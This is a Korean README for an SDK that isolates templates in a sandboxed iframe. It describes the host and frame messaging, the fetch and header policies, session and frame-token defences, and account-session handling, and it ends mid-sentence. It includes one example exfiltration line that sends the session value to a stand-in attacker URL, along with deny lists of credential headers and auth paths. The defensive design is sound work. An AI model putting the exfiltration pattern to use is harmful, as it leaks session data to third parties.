# @bstage-sdk/bridge

템플릿을 sandbox iframe에 격리해 실행할 때 쓰는 브리지. 플랫폼(호스트)과 프레임 사이의 메시지 프로토콜,
호스트 측 요청 정책, 프레임 측 클라이언트를 담습니다. 런타임 의존성은 없습니다.

격리는 **페이지·위젯(placement) 단위로 켜는 기능**입니다. 켜지 않은 페이지·위젯은 지금처럼 inline(Shadow DOM)으로 실행됩니다.
템플릿 코드는 바꿀 필요 없이 이 브리지를 지원하는 core·react로 다시 빌드하면 됩니다 — core·react가 프레임 안인지(`globalThis.__bstage_bridge__`)를 스스로
판별해 API 호출·로케일·네비게이션을 브리지로 보냅니다.

## 진입점

| 경로      | 쓰는 쪽               | 내용                                                                              |
| --------- | --------------------- | --------------------------------------------------------------------------------- |
| `.`       | 공용                  | 봉투·메시지 타입과 가드, 오류 코드, `createSession`·`createNonce`, `createSrcdoc` |
| `./host`  | 플랫폼(호스트 페이지) | `createBridgeHost`, fetch 정책 기본값                                             |
| `./frame` | 프레임 안             | `createBridgeClient`, `createBridgeFetch`                                         |

## 호스트에서

```ts
import {
  createNonce,
  createSession,
  createSrcdoc,
  IFRAME_ATTRIBUTES,
} from '@bstage-sdk/bridge'
import { createBridgeHost, DEFAULT_GATEWAY_DENY_SEGMENTS } from '@bstage-sdk/bridge/host'

const session = createSession()
const iframe = document.createElement('iframe')
iframe.setAttribute('sandbox', IFRAME_ATTRIBUTES.sandbox)
iframe.setAttribute('allow', IFRAME_ATTRIBUTES.allow)
iframe.setAttribute('referrerpolicy', IFRAME_ATTRIBUTES.referrerpolicy)
iframe.title = placementName

const host = createBridgeHost({
  iframe,
  session,
  hostOrigin: location.origin,
  init: {
    placementId, // 호스트가 만든 스코프 키 — 예: 페이지 `page:{경로}`, 위젯 `slot:{id}|{url}`
    surface: 'page', // 'page' | 'slot'
    phase,
    spaceId,
    locale,
    theme: { dark, colors }, // colors: 스테이지 컬러(선택) — 아래 「요청과 이벤트」 참고
    member: { signedIn },
    partnerOrigins, // 팬 토큰을 보낼 vibe 백엔드 목록(토큰 없이 부를 외부 API는 넣지 않는다)
    translations, // 선택: 현재 locale 번역 사전
    page: { path: location.pathname, search: location.search }, // 선택: 아래 "페이지 위치"
  },
  fetchImpl: platformFetch, // 같은 origin /gw — 인증·목적지 허용 목록을 적용하는 플랫폼 fetch
  partnerFetchImpl, // 선택: partnerOrigins용(토큰을 붙일지는 호스트가 결정)
  // externalFetchImpl, // 선택: 그 밖의 https용. 기본은 무인증 fetch
  pinnedHeaders: { 'x-bstage-tenant-id': spaceId },
  policy: {
    gatewayDenySegments: DEFAULT_GATEWAY_DENY_SEGMENTS, // 정책을 코드에 드러낸다(필요하면 [...상수, '추가'])
    allowExternal: true, // 외부 https 갈래는 옵트인(기본 false). 미리보기처럼 막을 호스트는 생략
  },
  handlers: { navigate, back, toast, resize, track, navigateExternal },
  storageBackend, // 선택: storage 요청을 리로드 뒤에도 남기려면 주입(아래 "storage")
})

iframe.srcdoc = createSrcdoc({
  nonce: createNonce(),
  session,
  hostOrigin: location.origin,
  assetOrigin,
  entryUrl,
  elementName,
  title: placementName,
  mediaOrigins, // 선택: 템플릿이 이미지·미디어를 불러올 정확한 https origin(최대 20개)
  imagesAnyHttps, // 선택: true면 img-src에 https: — 모든 https 이미지(기본 false)
  frameOrigins, // 선택: 템플릿이 <iframe>으로 임베드할 정확한 https origin(최대 10개, 기본 frame-src 'none')
  fontStylesheets, // 선택: 플랫폼이 assetOrigin에 미러링한 웹폰트 fonts.css URL(최대 4개, 아래 "CSP")
})
container.appendChild(iframe)

// 언마운트 시
host.dispose()
```

호스트는 `ev.source === iframe.contentWindow`, origin `"null"`, 봉투 형식, `payload.session === session`이
모두 맞는 메시지만 처리합니다. 토큰은 프레임으로 가지 않습니다 — 인증은 `fetchImpl`이 호스트 쪽에서 붙이고,
프레임에는 상태·statusText·content-type·본문 문자열만 돌아갑니다.

### 세션 수명과 프레임 자기 내비게이션

템플릿은 자기 프레임을 다른 URL로 옮길 수 있습니다(`location = 'https://attacker/#' + session`). sandbox 플래그는
내비게이션 뒤에도 남으므로 새 문서도 origin `"null"`이고 `contentWindow`도 같습니다 — `ev.source`·origin 검사만으로는
옛 문서와 새 문서를 가를 수 없고, 세션은 srcdoc 본문에 있어 템플릿이 읽어 URL로 넘길 수 있습니다. 호스트가 iframe의
두 번째 `load`에서 `dispose()`해도 새 문서의 스크립트는 `load`보다 먼저 돕니다. SDK는 이 틈을 다음으로 닫습니다
(호스트 코드 변경 없음).

- **세션당 문서 하나(프레임 토큰)**: 프레임 런타임이 부트스트랩 때 문서마다 128비트 토큰을 만들어 모든 봉투 최상위
  `frame`에 싣습니다. 호스트는 세션이 맞는 첫 메시지의 토큰에 세션을 묶고, 이후 **토큰이 없거나 다른** 메시지가 오면
  그 메시지를 처리하지 않고 즉시 `dispose()`합니다. 같은 토큰의 `ready` 재전송에는 계속 답하지만, 다른 문서의 두 번째
  핸드셰이크는 성립하지 않습니다. 세션을 URL로 받은 새 문서는 토큰을 모르므로 첫 메시지에서 세션이 끊깁니다.
- **토큰은 CSPRNG로만 만듭니다**: `crypto.getRandomValues`가 없으면 `Math.random`으로 대신하지 않고 브리지를 열지 않습니다(`frame-unload` 외에는 아무것도 보내지 않습니다).
- **핸드셰이크 전에는 이벤트를 보내지 않습니다**: `host.send`는 토큰이 묶이기 전에는 프레임에 보내지 않고 init에만 반영합니다. init에 접히지 않는 `visibility`는 마지막 값을 묶인 직후(init 뒤) 한 번 보냅니다. 공개되는 봉투 id 접두사와 따로 뽑습니다.
- **토큰은 템플릿 코드에 노출하지 않습니다**: 런타임 클로저에만 있고, 봉투는 객체 리터럴로 만들며(Object.prototype
  setter를 부르지 않습니다) 부트스트랩 때 `bind`해 둔 `parent.postMessage`로만 보냅니다. 호스트 → 프레임 메시지
  (init·응답·이벤트)에는 실리지 않습니다. 그래서 템플릿이 `Object.assign`·`Function.prototype.*`·`Object.prototype`
  setter를 가로채도 보이는 것은 세션뿐입니다(테스트로 고정). 세션은 템플릿이 읽을 수 있습니다 — 같은 문서이고 srcdoc 본문에
  있기 때문입니다. 세션은 "이 iframe의 메시지"라는 표식일 뿐 비밀로 취급하지 않습니다.
- **`frame-unload`**: 부트스트랩이 `pagehide`(capture, 템플릿보다 먼저 등록)에서 `evt:frame-unload`를 동기로 보냅니다.
  **전송을 가장 먼저** 하고, 전송 경로는 객체 리터럴과 부트스트랩 때 잡아 둔 참조(`bind`한 `postMessage`,
  `PageTransitionEvent.prototype.persisted` 원본 접근자를 `Function.prototype.call.bind`로 묶은 것)만 씁니다.
  `clearInterval`·`clearTimeout`도 부트스트랩 때 잡고, 타이머·대기 요청 정리는 전송 뒤 각각 try로 감쌉니다. 그래서
  템플릿이 **리스너가 살아 있는 동안** 전역·프로토타입(`clearInterval`·`clearTimeout`·`Map.prototype.forEach`·`Error`·
  `Function.prototype.call`·`persisted` 접근자)을 바꾸거나 던지게 해도 전송은 막히지 않습니다(테스트로 고정).
  `persisted` 읽기가 실패하면 bfcache 진입이 아닌 것으로 보고 보냅니다(실패는 끊는 쪽으로).
  보장하지 **않는** 것: 템플릿이 `document.open()`으로 창의 이벤트 리스너를 모두 지운 뒤 내비게이션하면 `pagehide`
  처리기 자체가 돌지 않습니다 — 이때는 프레임 토큰과 호스트의 두 번째 `load` dispose에 기댑니다.
  호스트는 받는 즉시 `dispose()`합니다 — 이후 메시지는 무시되고, dispose 뒤 끝난 요청의 응답도 프레임에 보내지 않습니다.
  프레임 쪽 대기 요청은 `UNSUPPORTED`로 바로 거절됩니다. bfcache 진입(`persisted: true`)에는 보내지 않습니다(복원되면 같은 문서가 계속 씁니다).
- **`onDispose(reason)`**(선택): 호스트가 dispose될 때 한 번 불립니다. `'frame-unload'`·`'frame-mismatch'`는 호스트가
  스스로 끊은 경우, `'manual'`은 `dispose()` 호출입니다. 임베더는 이 콜백에서 iframe을 바로 걷어 낼 수 있습니다(콜백 예외는 삼킵니다).
  `beforeunload`·`unload`는 쓰지 않습니다 — `beforeunload`는 호스트 페이지 자체의 이동에도 프레임에 오므로 이동이
  취소되거나 bfcache에서 복원되면 멀쩡한 템플릿이 끊기고, 하위 프레임의 `unload` 리스너는 호스트 페이지의 bfcache를
  막고 폐기 중인 API다.

**남는 위험(정직하게)**

- 막는 것은 "새 문서가 유효한 교환을 하는 것"입니다. 새 문서가 **메시지를 보내지 않고 기다리면**, 호스트가 알아채기
  전까지(`frame-unload` 처리 또는 두 번째 `load`) `host.send`로 보내는 이벤트(`locale`·`theme`·`member`의
  `signedIn`·`nickname`·`slot.context`·`visibility`)를 받을 수 있습니다. Chromium은 다른 프로세스로 가는 하위 프레임
  내비게이션에서 옛 문서의 `pagehide`를 새 문서 커밋과 병렬로 돌리므로 이 틈은 0이 아닙니다. 이벤트·init에 민감 정보를
  싣지 않는다는 원칙이 여기서도 경계입니다.
- 토큰 비공개는 JS 수준 보장입니다. 엔진 버그나 이 SDK가 놓친 관찰 경로로 원래 문서의 템플릿이 토큰을 얻어 URL로 넘기면,
  새 문서는 `frame-unload`가 처리되기 전까지 유효한 요청을 보낼 수 있습니다. 이 경우의 마지막 방어선은 `frame-unload`와
  호스트의 두 번째 `load` dispose다.
- **진행 중인 요청의 응답**: 원래 문서가 보낸 요청의 응답이 내비게이션 뒤·dispose 전에 끝나면, 호스트는 그 응답을
  `iframe.contentWindow`(= 새 문서)로 보냅니다. 새 문서는 응답 봉투를 읽을 수 있습니다. dispose 뒤에 끝난 응답은 버리지만
  호스트 쪽 fetch 자체를 중단하지는 않습니다(dispose 시 진행 중 fetch abort는 후속 과제).
- 세션을 아는 쪽(= 그 프레임의 템플릿)은 잘못된 토큰을 보내 자기 세션을 끊을 수 있습니다. 자기 자신에 대한 서비스 거부일 뿐입니다.
- 호스트는 srcdoc마다 새 세션(`createSession()`)을 만들고 세션 하나에 `createBridgeHost`를 하나만 둡니다. 같은 세션으로
  호스트를 다시 만들면 묶임이 새로 시작됩니다.
- **같은 srcdoc의 재로드·재삽입에는 새 호스트가 필요합니다**: iframe을 DOM에서 옮기거나 다시 넣거나 `srcdoc`를 다시 설정하면
  새 문서(새 프레임 토큰)가 뜨므로, 옛 호스트는 `frame-unload`나 `frame-mismatch`로 끊기고 그 문서는 브리지를 쓰지 못합니다.
  이때는 새 세션으로 `createSrcdoc`·`createBridgeHost`를 다시 만듭니다(`onDispose`로 감지할 수 있습니다).

### fetch 정책

`new URL(url, hostOrigin)`으로 정규화한 뒤 목적지를 네 갈래로 나눕니다.

| 갈래       | 조건                                                                                                              | fetch               | 자격증명·헤더                                                                         |
| ---------- | ----------------------------------------------------------------------------------------------------------------- | ------------------- | ------------------------------------------------------------------------------------- |
| `gateway`  | 같은 origin, 경로가 `gatewayPrefixes`(기본 `["/gw/"]`, `/gw` 정확 일치 포함) 안·거절 규칙 밖                      | `fetchImpl`         | `credentials: 'same-origin'`, 템플릿 헤더 + `pinnedHeaders`                           |
| `partner`  | `partnerOrigins`(**팬 토큰을 보낼 vibe 백엔드**, https 정확한 origin, 최대 10개, hostOrigin 제외)와 정확히 일치   | `partnerFetchImpl`  | `credentials: 'omit'`, `referrerPolicy: 'no-referrer'`, 템플릿 헤더 + `pinnedHeaders` |
| `external` | 그 밖의 https origin(hostOrigin 아님). **등록 불필요**. `policy.allowExternal: true`일 때만(기본 `false`, 옵트인) | `externalFetchImpl` | `credentials: 'omit'`, `referrerPolicy: 'no-referrer'`, 허용 헤더만                   |
| 거절       | http, userinfo, 비 http 스킴, 같은 origin의 `/gw` 밖·거절 경로, `allowExternal`을 켜지 않았을 때의 external       | —                   | `FORBIDDEN_DESTINATION`                                                               |

- 세 갈래 모두 `redirect: 'error'`, 메서드·본문 상한·분당/동시 요청 상한·응답 본문 상한이 같게 적용됩니다.
- 같은 origin은 gateway 규칙만 적용합니다. hostOrigin을 파트너 목록에 넣어도 `/gw` 밖 경로는 열리지 않고, external로도 통과하지 않습니다.
- 토큰이 실리는 요청(gateway·partner)에는 템플릿이 붙인 헤더가 그대로 가고 그 위에 `pinnedHeaders`가 덮입니다. external에는 허용 헤더만 가고 `pinnedHeaders`는 싣지 않습니다.
- external·partner 기본 fetch는 `globalThis.fetch`를 쿠키·인증 헤더·Referer 없이 부릅니다. 응답은 호스트 페이지 origin 기준 CORS를 따릅니다.
- external은 요청이 사용자 브라우저에서 호스트 `Origin`으로 나가므로 **IP 리터럴·단일 레이블·빈 레이블·로컬/예약 이름(`localhost`·`local`·`internal`·`home.arpa`·`test`·`invalid`·`example`·`lan`·`corp`·`intranet`·`localdomain`과 그 하위)·
  호스트와 같은 호스트명(다른 포트·끝 점 몇 개든)**을 겨누지 못합니다(사설 IP로 풀리는 DNS 이름은 브라우저의 Local Network Access가 다룹니다).
  `x-bmf-sdk-version` 같은 비단순 헤더를 external에 실으면 CORS preflight가 생겨 공개 API가 거절할 수 있습니다.
- `externalFetchImpl`에 `fetchImpl`(인증 fetch)이나 `partnerFetchImpl`(팬 토큰 fetch)을 그대로 넘기면 생성 시 `TypeError`.
- `partnerFetchImpl`에 `fetchImpl`(게이트웨이 인증 fetch)을 그대로 넘겨도 생성 시 `TypeError` — 파트너 갈래에는 게이트웨이 경로 거절 규칙이 적용되지 않습니다.
- **알려진 한계(external)**: 호스트명 검사는 이름만 봅니다. ① 같은 사이트의 다른 호스트(예: 호스트가 `space.example.com`일 때 `api.example.com`)로의
  무인증 요청은 막지 않습니다 — 쿠키·인증 헤더는 싣지 않지만, 그 호스트가 호스트 origin에 CORS를 열어 두었다면 응답을 읽을 수 있습니다.
  ② 공개 DNS 이름이 사설·루프백 IP로 풀리는 경우(DNS rebinding 포함)는 SDK가 판정하지 못하고 브라우저의 Local Network Access에 맡깁니다.
  둘 다 막아야 하는 호스트는 `allowExternal`을 끄거나 `externalFetchImpl`에서 목적지를 직접 걸러야 합니다.
- 같은 origin 경로 구조 검사(navigate와 공용): 원문을 `decodeURIComponent`로 최대 3회 고정점까지 풀고,
  디코딩 실패(overlong·잘못된 UTF-8, 예: `%c0%af`)·고정점 미도달이거나 어느 단계에든 역슬래시·`;`·NUL/제어문자·
  점 세그먼트(`/../`·`/./`·끝의 `/..`·`/.`)가 있으면 거절합니다. 세그먼트 안 정상 인코딩(`/gw/x/a%2Fb`)은 통과.
  navigate는 여기에 `//` 금지와 `new URL(path, hostOrigin).origin === hostOrigin`을 더합니다.
- **게이트웨이 거절 접두사** `gatewayDenyPrefixes`(기본 `["/gw/account/v1/auth/", "/gw/account/v1/users/logout"]`):
  토큰 갱신은 refresh 쿠키로 새 access token을 응답 본문에 돌려주므로 프레임이 닿으면 안 됩니다. 디코딩·슬래시 병합·
  소문자화한 모든 단계로 비교하며, 걸리면 `FORBIDDEN_DESTINATION`. 여기에 **거절 세그먼트** `gatewayDenySegments`
  (기본 `DEFAULT_GATEWAY_DENY_SEGMENTS` = `auth`·`logout`·`mfa`·`token`·`oauth`·`sso`·`debug`·`debugger`·`xdebug`·`withdraw`)를
  경로 어디에 있든 막습니다(호스트가 넘긴 값은 소문자로 정규화해 비교) — 실제 인증 경로는 `/gw/svc/account/api/v1/auth/token/refresh`처럼 서비스·버전 접두사가 붙기 때문입니다.
  기본값은 패키지 버전마다 늘 수 있습니다. 호스트는 상수를 명시해 넘겨 정책을 코드에 드러내고, 고정이 필요하면 리터럴 목록을 넘깁니다. 이와 별개로 **`token`이 들어간 세그먼트**
  (`tokens`·`access-tokens`·`refreshToken`)는 정책과 무관하게 항상 거절합니다 — `device-tokens`·`tokenization` 같은 정상 API도
  격리 프레임에서는 부를 수 없습니다(수용한 제약). 거절 규칙은 gateway 경로에만 적용합니다.
- userinfo가 붙은 URL은 거절합니다.
- 메서드는 GET·HEAD·POST·PUT·PATCH·DELETE.
- 요청 헤더(키는 소문자로 정규화):
  - **토큰이 실리는 요청(gateway·partner)**: 템플릿이 붙인 헤더를 inline 실행과 같이 그대로 넘깁니다(`x-bmf-language` 등 사용자 정의 헤더 포함,
    최대 `MAX_PASS_THROUGH_HEADERS`=32개 — 넘으면 `BAD_REQUEST`). 다음은 프레임 값을 버립니다.
    - 자격증명(`CREDENTIAL_HEADERS`): `authorization`·`proxy-authorization`·`authentication`·`cookie`·CF Access 3종·`x-api-key`·`api-key`·
      `x-auth-token`·`x-access-token`·`x-amz-security-token`·`x-csrf-token`·`x-xsrf-token`. 토큰은 호스트의 주입 fetch만 붙입니다.
    - 조직·스테이지 식별(`HOST_ONLY_HEADERS`): `x-bstage-tenant-id`·`x-bstage-org-id`·`x-bstage-enterprise-id`·`x-bmf-space-id`·`x-bmf-sid`.
      호스트가 `pinnedHeaders`로 준 값만 실립니다.
    - 라우팅·신뢰(`ROUTING_HEADERS`·`ROUTING_HEADER_PREFIXES`): `host`·`forwarded`·`x-real-ip`·`x-client-ip`·`true-client-ip`·
      `x-original-url`·`x-rewrite-url`·`x-original-method`·`x-http-method-override`·`x-http-method`·`x-method-override`·`x-bmf-tier`,
      접두사 `x-forwarded-`·`x-envoy-`·`x-amz-`·`proxy-`·`sec-`·`cf-`.
    - `pinnedHeaders`의 다른 키는 템플릿 값을 덮습니다.
  - **external**: `content-type`·`accept`·`accept-language`, 앱 헤더 `x-bstage-app-id`·`x-bstage-app-key`, `x-bmf-sdk-version`만 통과(대소문자 무시).
  - 이름이 올바르지 않거나 값이 문자열이 아니거나 개행·NUL이 든 헤더는 버립니다.
  - 템플릿의 `BstageClient`가 `x-bstage-tenant-id` 헤더를 보내고 파트너 백엔드가 `x-bmf-space-id` 헤더를 요구할 수 있으므로 호스트는
    `pinnedHeaders: { 'x-bstage-tenant-id': spaceId, 'x-bmf-space-id': spaceId }`처럼 현재 스테이지 값을 고정해야 합니다.
  - 파트너 백엔드는 템플릿이 보내는 비단순 헤더(`x-bmf-*` 등)를 CORS `Access-Control-Allow-Headers`에 열어 두어야 합니다.
- 본문은 문자열만, UTF-8 바이트로 `maxBodyBytes`(기본 1MB) 이하. 프레임별 분당 `maxRequestsPerMinute`(기본 300,
  resize 제외), 동시 진행 fetch 16개, toast 분당 5회, ready 응답 초당 2회, resize 초당 30회.
- 응답 본문은 스트림으로 읽으며 `maxResponseBytes`(기본 10MB)를 넘는 순간 취소합니다.
- 호출 인자: gateway는 `fetchImpl(url, { method, headers, body, credentials: 'same-origin', redirect: 'error' })`,
  partner·external은 `partnerFetchImpl`·`externalFetchImpl(url, { ..., credentials: 'omit', redirect: 'error', referrerPolicy: 'no-referrer' })`.

### 파트너·외부 fetch

`fetchImpl`(플랫폼 인증 fetch)은 **같은 origin `/gw` 요청에만** 씁니다 — `/gw` 밖 같은 origin 경로에 쓰지 않습니다
(정책이 그런 요청을 만들지 않으며, 주입하는 쪽도 그 용도로 재사용하지 않습니다).

`partnerFetchImpl`의 기본값은 `globalThis.fetch`를 쿠키 없이(`credentials: 'omit'`), 인증 헤더 없이,
`redirect: 'error'`로 부릅니다. 파트너 요청은 플랫폼 인증 fetch(`fetchImpl`)를 거치지 않습니다.
**인증을 붙이는 `partnerFetchImpl`을 주입하는 쪽은, 파트너 백엔드가 받은 자격증명을 응답 본문에 되돌려
프레임으로 흘릴 수 있다는 위험을 받아들이는 것입니다.** 그래서 `partnerOrigins`에는 팬 토큰을 보낼 vibe 백엔드만 넣습니다.

`externalFetchImpl`의 기본값도 같은 무인증 fetch다. 토큰 없이 부르는 공개 API·CDN은 등록 없이 이 갈래로 갑니다.
external에 인증을 붙이는 fetch를 주입하지 않습니다. 외부 갈래는 **옵트인**입니다 — 켜면 프레임이 임의 https로 데이터를 보내고 응답을 읽는 양방향 채널이 생기므로, 패키지를 올리기만 해서 열리지 않게 기본을 `false`로 둡니다. 외부 호출을 허용하는 호스트만 `allowExternal: true`를 명시합니다(콘솔 미리보기 등은 생략).

## 요청과 이벤트

| 요청(프레임 → 호스트) | payload                             | 비고                                                                                                                                                                                        |
| --------------------- | ----------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `fetch`               | `{ url, method?, headers?, body? }` | 위 정책                                                                                                                                                                                     |
| `navigate`            | `{ path, replace?, reload? }`       | `/`로 시작, `//`·`/\`·공백·제어문자 거절. 옵션은 boolean만                                                                                                                                  |
| `back`                | `{}`                                |                                                                                                                                                                                             |
| `openExternal`        | `{ url }`                           | https만. 처리기가 없으면 `noopener,noreferrer`로 새 창                                                                                                                                      |
| `navigateExternal`    | `{ url }`                           | 같은 탭 외부 이동. https만(userinfo 거절). 처리기 `navigateExternal`이 이동 여부를 정한다. 처리기가 없으면 `UNSUPPORTED`(새 창으로 대신하지 않음). 프레임당 분당 3회(넘으면 `RATE_LIMITED`) |
| `toast`               | `{ message, kind? }`                | 500자에서 자름                                                                                                                                                                              |
| `resize`              | `{ height }`                        | 0~200000px, rAF 디바운스                                                                                                                                                                    |
| `track`               | `{ name, params? }`                 | 이름 100자, params 직렬화 4KB                                                                                                                                                               |
| `storage`             | `{ op, key, value? }`               | 페이지·위젯(placement) 단위(키 50개, 값 4KB). 기본은 메모리, 호스트가 `storageBackend`를 주입하면 영속. 아래 "storage"                                                                      |
| `log`                 | `{ level, message }`                | real phase에서는 버림                                                                                                                                                                       |
| `report`              | `{ kind, message, frames, count }`  | 템플릿 에러 보고. 아래 "에러 보고"                                                                                                                                                          |
| `session`             | `{ op, body }`                      | 계정 세션 작업. 아래 "계정 세션"                                                                                                                                                            |
| `otp`                 | `{ op, body }`                      | SMS OTP 중계. 아래 "계정 세션"                                                                                                                                                              |

이벤트(호스트 → 프레임, `host.send`): `slot.context`·`locale`(`{ locale, translations? }`)·`member`·`theme`·`visibility`·`page`(`{ path, search }`).

`theme`(`{ dark, colors? }`)는 **전체 상태**다. `colors`(`StageColors`: `button`·`buttonText`·`buttonWeakA`·`star`)는 스테이지 운영자가 고른 컬러의 **현재 테마 값**이며, 프레임 부트스트랩이 프레임 `:root`의 `--button-color`·`--button-text-color`·`--button-weak-a-color`·`--star-color`로 깐다(디자인 토큰 `color.picker.*`가 이 변수를 본다). 그래서 다크 전환이나 값 변경 때마다 새 모드 값으로 `colors`까지 함께 보내야 한다 — `{ dark }`만 보내면 네 변수가 지워져 기본값으로 돌아간다. 값은 hex(3·4·6·8자리)와 `rgb()`·`rgba()`·`hsl()`·`hsla()` 숫자 표기만 통과하고(`isStageColorValue`), 나머지 키·값은 호스트와 프레임 양쪽에서 버린다.

오류 코드: `FORBIDDEN_DESTINATION`·`FORBIDDEN_METHOD`·`BODY_TOO_LARGE`·`RATE_LIMITED`·`BAD_REQUEST`·`TIMEOUT`·`NETWORK_ERROR`·`UNSUPPORTED`·`NOT_ALLOWED`·`STORAGE_UNAVAILABLE`.
프레임 요청은 15초 안에 응답이 없으면 `TIMEOUT`. 핸드셰이크(`ready`)는 init을 받을 때까지 재전송합니다(처음 10초는 250ms, 이후 2초 간격).
프레임 → 호스트 봉투에는 최상위 `frame`(프레임 토큰)이 붙고, 문서가 내려갈 때 `evt:frame-unload`(`FRAME_UNLOAD_EVENT`)가 갑니다(위 "세션 수명").

### 페이지 위치 (`init.page`·`page` 이벤트)

호스트 페이지의 경로·쿼리를 프레임에 알립니다(프레임은 opaque origin이라 호스트 `location`을 읽을 수 없습니다).
`path`는 `/`로 시작하고 2048자 이하, `search`는 빈 문자열이거나 `?`로 시작하고 8192자 이하입니다(외부 로그인 콜백 쿼리가 2048자를 넘기 때문에 따로 둡니다). 해시는 싣지 않습니다.
형식이 틀리면 init에서는 필드를 빼고, `host.send('page', …)`는 던지지 않고 그 이벤트를 버립니다. 이벤트는 프레임 init
스냅샷에도 반영됩니다. 템플릿은 core `getPageLocation()`·`onPageLocationChange()`로 읽습니다.

**어느 배치에 실을지는 SDK가 정하지 않습니다 — 호스트가 정합니다.** 계정 세션 배치(`account-session`)와 플랫폼 인증
콜백 경로(OAuth `code`·`state`가 쿼리에 있는 페이지)에는 `page`를 싣지도 보내지도 마세요. 쿼리는 그대로 템플릿 코드에
넘어가므로 토큰·일회용 코드가 든 URL을 넘기지 않는 것은 호스트 책임입니다.

### storage

`storage` 요청은 `${spaceId}\u0000${placementId}` 스코프로 나뉩니다(placement당 키 50개, 값 4096자, 키 200자).

- **기본(`storageBackend` 생략)**: 브리지 모듈 메모리. 같은 페이지 세션에서 같은 placement가 다시 마운트되면 이어 쓰고,
  호스트 페이지를 새로 열면 사라집니다.
- **주입(`storageBackend`)**: `StorageBackend`(`get`·`set`·`remove`·`keys(prefix)`, 동기)에
  `${spaceId}\u0000${placementId}\u0000${key}` 전체 키로 씁니다. `keys(prefix)`는 그 접두사로 시작하는 **전체 키**를
  돌려줘야 합니다(키 상한을 여기로 셉니다). `set`(또는 상한 확인용 `keys`)이 던지면 `STORAGE_UNAVAILABLE`, `get`이
  던지면 `null`, `remove`의 예외는 무시합니다. 이 경로에서는 `\u0000`이 든 키를 거절합니다. 호스트 localStorage를 감싸면
  리로드 뒤에도 남습니다.
- 어느 쪽이든 템플릿이 마음대로 읽고 쓰는 값입니다. **토큰·시크릿·개인정보를 저장하는 곳과 섞지 말고**, 템플릿에도
  그런 값을 담지 않도록 안내합니다.

### 같은 탭 외부 이동 (`navigateExternal`)

프레임 안에서 `window.open`은 sandbox(`allow-popups` 없음) 때문에 아무 일도 하지 않고, `location.assign`으로 직접 나가면
프레임 자기 내비게이션이 되어 세션이 끊기고(위 "세션 수명") 콘솔 격리 검사에도 걸립니다. 그래서 같은 탭 외부 이동은
호스트에 요청합니다. 호스트는 `validateExternalUrl`(https만, userinfo 거절)로 검증한 href를 `handlers.navigateExternal`로
넘기고, 이동 여부는 처리기가 정합니다(확인 창을 띄우거나 바로 이동). b.stage 웹은 확인 창 없이 바로 이동하되, 사용자 활성화
(`navigator.userActivation.isActive`)가 없으면 무시합니다. 처리기가 없으면 `UNSUPPORTED`입니다 — `openExternal`과
달리 기본 동작(새 창)으로 대신하지 않습니다.

### 계정 세션 (`session`·`otp`)

가입·소셜 가입·재인증 화면처럼 **로그인 쿠키를 설정해야 하는 템플릿**을 격리 프레임에서 돌리기 위한 요청입니다.
프레임은 토큰을 받지 않습니다 — 호스트가 정해진 계정 엔드포인트를 대신 부르고, 성공하면 **호스트에서** 로그인 쿠키를 설정합니다.

- **권한(fail-closed)**: `init.capabilities`에 `account-session`(`ACCOUNT_SESSION_CAPABILITY`)이 있고 `surface: 'page'`일 때만 처리합니다.
  아니면 실행기를 주입했어도 `NOT_ALLOWED`. 권한은 호스트가 가진 배치 설정으로 정해야 합니다(manifest·프레임 메시지 아님).
  권한은 있는데 실행기가 없으면 `UNSUPPORTED`.
- **실행기**: 임베더가 `sessionImpl(op, body)`·`otpImpl({ op, endpoint, purpose, body })`를 주입합니다. 브리지는 그 앞뒤에서
  op 허용 목록, 본문 재구성(허용 필드만), 응답 정제, 결속, 상한을 지킵니다.
- **op**: `session` — `signup`·`signupSocial`·`loginAfterSignup`·`phoneReverify`. `otp` — `sendSignup`·`sendPhoneChange`·
  `verifySignup`·`verifyPhoneChange`(purpose는 op로 고정, 프레임이 고르지 않는다).
- **본문 허용 목록**: signupSocial의 OAuth `code`·`state`, phoneReverify의 `reverificationToken`은 받지 않습니다 — 호스트가 자기 URL·보관소에서 채웁니다.
- **응답 정제**: session 결과는 `ok·status·code·message·httpStatus·createdAt(가입만)·next`만, 그 전에 이름에 `token`이 든 키를
  깊이와 무관하게 지웁니다. `next.path`는 같은 origin 앱 경로만(아니면 버림)이고 `reload: true`가 붙습니다 — 프레임 SDK가 그 경로로
  전체 리로드 이동을 요청합니다. otp 결과는 `ok·status·data(허용 필드)·error(code·message.en/vi·retryAfterSeconds)`. verify의
  `verificationToken`은 휴대폰 인증 증빙이라 그대로 싣습니다(템플릿이 가입·회원정보 수정 본문에 넣는다).
- **결속**: `loginAfterSignup`은 같은 프레임 세션에서 직전 `signup`이 **성공(`ok`)하며** `LOGIN_REQUIRED`를 돌려준 **같은 이메일**로
  **60초 안에 한 번**만. 상한에 걸린 요청은 결속을 소비하지 않습니다.
- **상한**: session 분당 5회·프레임 세션당 20회, otp 발송 분당 3회·확인 분당 10회. 이 값은 **편의 제한이지 통제가 아닙니다** —
  페이지를 다시 열면 초기화됩니다. 대량 가입·SMS 펌핑의 정본 통제는 서버(계정 API·OTP 게이트웨이)의 번호·스테이지·IP 단위 제한입니다.
  분당 상한은 호스트 탭의 `sessionStorage`(배치별 키, 옵션 `accountStateStore`로 교체 가능, 접근 불가면 메모리)에 두어
  **리로드로 호스트가 다시 만들어져도 이어집니다**(60초 창이라 스스로 풀린다). 프레임당 누적(20회)은 호스트마다 새로 세며
  허용된 시도는 실행기 결과와 무관하게 셉니다. `navigate`의 `reload`는 이 호스트에서 로그인이 성립한(`ok`·`SUCCESS`)
  세션 작업 뒤 **60초 안에 한 번만** 받습니다(아니면 `NOT_ALLOWED`).
- **남는 위험(권한 배치 한정)**: `loginAfterSignup` 예외 자체는 "방금 가입한 계정으로 로그인"이라, 권한을 받은 템플릿은 방문자를
  자기가 방금 가입시킨 계정으로 로그인시킬 수 있습니다. 그래서 권한은 운영자가 검토한 1st-party 배치에만 줍니다.
- **init 계정 필드**(권한이 있을 때만): `capabilities`·`query`(`socialType`만)·`country`·`space`(`title`·`corporation.name/country`)·
  `reverification`(`available`·`expiresAt` — 토큰 값 없음).
- 템플릿은 이 요청을 직접 쓰지 않고 `@bstage-sdk/core/account`(또는 react `useAccountSession`)를 씁니다.

### 에러 보고 (`report`)

격리 프레임이 잡은 템플릿 에러를 호스트로 올리는 요청입니다. payload는
`{ kind: 'error' | 'rejection' | 'load', message, frames, count }`.

- 호스트는 형식을 엄격히 검사합니다 — message ≤300자, frames ≤10개·각 ≤200자, count는 1~100 정수. 넘으면 잘라 받지 않고
